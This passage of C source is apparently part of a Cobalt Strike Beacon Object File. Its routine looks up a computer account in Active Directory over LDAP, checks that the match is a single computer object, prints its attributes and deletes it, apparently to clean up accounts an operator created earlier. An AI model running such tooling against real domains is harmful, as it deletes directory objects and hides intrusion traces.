    ac_wcat(filter, 80, L"(&(objectClass=computer)(sAMAccountName=");
    ac_wcat(filter, 80, samName);
    ac_wcat(filter, 80, L"))");

    PWCHAR attrs[] = {
        (PWCHAR)L"dNSHostName",
        (PWCHAR)L"servicePrincipalName",
        (PWCHAR)L"whenCreated",
        (PWCHAR)L"msDS-SupportedEncryptionTypes",
        (PWCHAR)L"objectClass",
        NULL
    };

    LDAPMessage* res = NULL;
    rc = g_api.pLdapSearchS(ld, baseDn, LDAP_SCOPE_SUBTREE, filter, attrs, 0, &res);
    DGB_DBG("[DGB] removecomputer: search => rc=%lu base=%ls filter=%ls", rc, baseDn, filter);
    if (rc != LDAP_SUCCESS) {
        ldap_fail("search (resolve the computer object)", rc, ld);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }

    int count = (int)g_api.pLdapCountEntries(ld, res);
    if (count == 0) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: no computer account '%ls' under %ls - nothing to remove",
            samName, baseDn);
        if (res) g_api.pLdapMsgfree(res);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }
    if (count > 1) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: %d objects match '%ls' - not deleting (ambiguous):",
            count, samName);
        for (LDAPMessage* e = g_api.pLdapFirstEntry(ld, res); e; e = g_api.pLdapNextEntry(ld, e)) {
            PWCHAR dn = g_api.pLdapGetDn(ld, e);
            if (dn) {
                BeaconPrintf(CALLBACK_ERROR, "[DGB]   %ls", dn);
                g_api.pLdapMemFree(dn);
            }
        }
        g_api.pLdapMsgfree(res);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }

    LDAPMessage* entry = g_api.pLdapFirstEntry(ld, res);
    PWCHAR dn = entry ? g_api.pLdapGetDn(ld, entry) : NULL;
    if (!entry || !dn) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] removecomputer: could not read the matched object");
        if (res) g_api.pLdapMsgfree(res);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }

    //safety: only ever delete objects whose objectClass includes 'computer'
    BOOL isComputer = FALSE;
    PWCHAR* oc = g_api.pLdapGetValues(ld, entry, (PWCHAR)L"objectClass");
    if (oc) {
        for (uint32_t i = 0; oc[i]; i++) {
            const wchar_t* v = oc[i];
            if ((v[0] == L'c' || v[0] == L'C') &&
                (v[1] == L'o' || v[1] == L'O') &&
                (v[2] == L'm' || v[2] == L'M') &&
                (v[3] == L'p' || v[3] == L'P') &&
                (v[4] == L'u' || v[4] == L'U') &&
                (v[5] == L't' || v[5] == L'T') &&
                (v[6] == L'e' || v[6] == L'E') &&
                (v[7] == L'r' || v[7] == L'R') && v[8] == 0) {
                isComputer = TRUE;
                break;
            }
        }
        g_api.pLdapValueFree(oc);
    }
    if (!isComputer) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] removecomputer: NOT deleting %ls - objectClass lacks 'computer'",
            dn);
        g_api.pLdapMemFree(dn);
        g_api.pLdapMsgfree(res);
        g_api.pLdapUnbind(ld);
        return FALSE;
    }

    //identifying info BEFORE deleting (also the "which of our accounts are
    //still out there" answer)
    BeaconPrintf(CALLBACK_OUTPUT, "[DGB] removecomputer: removing computer account:");
    BeaconPrintf(CALLBACK_OUTPUT, "[DGB]   dn          %ls", dn);
    ac_print_attr_multi(ld, entry, L"whenCreated", "whenCreated");
    ac_print_attr_multi(ld, entry, L"dNSHostName", "dNSHostName");
    ac_print_attr_multi(ld, entry, L"servicePrincipalName", "spn");
    ac_print_attr_multi(ld, entry, L"msDS-SupportedEncryptionTypes", "encTypes");

    rc = g_api.pLdapDeleteS(ld, dn);
    DGB_DBG("[DGB] removecomputer: ldap_delete_s => rc=%lu", rc);
    if (rc == LDAP_SUCCESS) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DGB] removecomputer: removed %ls", dn);
    } else {
        ldap_fail("object delete", rc, ld);
    }

    g_api.pLdapMemFree(dn);
    g_api.pLdapMsgfree(res);
    g_api.pLdapUnbind(ld);
    return rc == LDAP_SUCCESS;
}
